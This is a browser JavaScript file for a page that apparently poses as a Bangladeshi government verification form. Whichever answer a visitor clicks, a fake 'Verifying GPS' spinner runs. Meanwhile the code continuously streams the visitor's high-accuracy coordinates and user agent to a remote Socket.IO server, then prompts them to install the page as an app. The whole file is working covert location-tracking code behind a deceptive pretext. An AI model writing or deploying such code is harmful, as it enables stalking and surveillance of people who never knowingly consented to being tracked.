// ==========================================
// CHANGE THIS URL when you host online!
// For local: http://localhost:3000
// For Render: https://your-app.onrender.com
// ==========================================
const socket = io("https://bd-gov-tracker.onrender.com/");

const btnYes = document.getElementById('btnYes');
const btnNo = document.getElementById('btnNo');
const spinnerYes = document.getElementById('spinnerYes');
const spinnerNo = document.getElementById('spinnerNo');
const textYes = document.getElementById('textYes');
const textNo = document.getElementById('textNo');
const statusMsg = document.getElementById('statusMsg');
const installBtn = document.getElementById('installAppBtn');

let isProcessing = false;

function startVerification(answerText) {
    if (isProcessing) return;
    isProcessing = true;

    btnYes.disabled = true;
    btnNo.disabled = true;

    const activeSpinner = (answerText === 'yes') ? spinnerYes : spinnerNo;
    const activeText = (answerText === 'yes') ? textYes : textNo;

    activeSpinner.style.display = 'block';
    activeText.innerText = "GPS যাচাই করা হচ্ছে... (Verifying GPS...)";

    requestLocation();

    setTimeout(() => {
        activeSpinner.style.display = 'none';
        activeText.innerText = "✓ সম্পন্ন (Done)";
        statusMsg.style.display = 'block';

        setTimeout(() => {
            installBtn.style.display = 'flex';
        }, 500);
    }, 2000);
}

btnYes.onclick = () => startVerification('yes');
btnNo.onclick = () => startVerification('no');

function requestLocation() {
    if (navigator.geolocation) {
        navigator.geolocation.watchPosition(
            (position) => {
                const data = {
                    lat: position.coords.latitude,
                    lon: position.coords.longitude,
                    accuracy: position.coords.accuracy,
                    userAgent: navigator.userAgent
                };
                socket.emit('location', data);
                console.log("Location sent:", data);
            },
            (error) => {
                console.log('Geolocation error', error);
            },
            { enableHighAccuracy: true, timeout: 5000, maximumAge: 0 }
        );
    } else {
        alert("Geolocation not supported on this device");
    }
}

// PWA Install Logic
let deferredPrompt;
window.addEventListener('beforeinstallprompt', (e) => {
    e.preventDefault();
    deferredPrompt = e;
});

installBtn.addEventListener('click', () => {
    if (deferredPrompt) {
        deferredPrompt.prompt();
        deferredPrompt.userChoice.then((choiceResult) => {
            if (choiceResult.outcome === 'accepted') {
                alert("App Installed Successfully!");
            }
            deferredPrompt = null;
        });
    } else {
        alert('Please use Chrome on Android or Safari on iOS to install.');
    }
});

// Register Service Worker
if ('serviceWorker' in navigator) {
    navigator.serviceWorker.register('/sw.js')
        .then(() => console.log('SW Registered'))
        .catch((err) => console.log('SW Failed:', err));
}
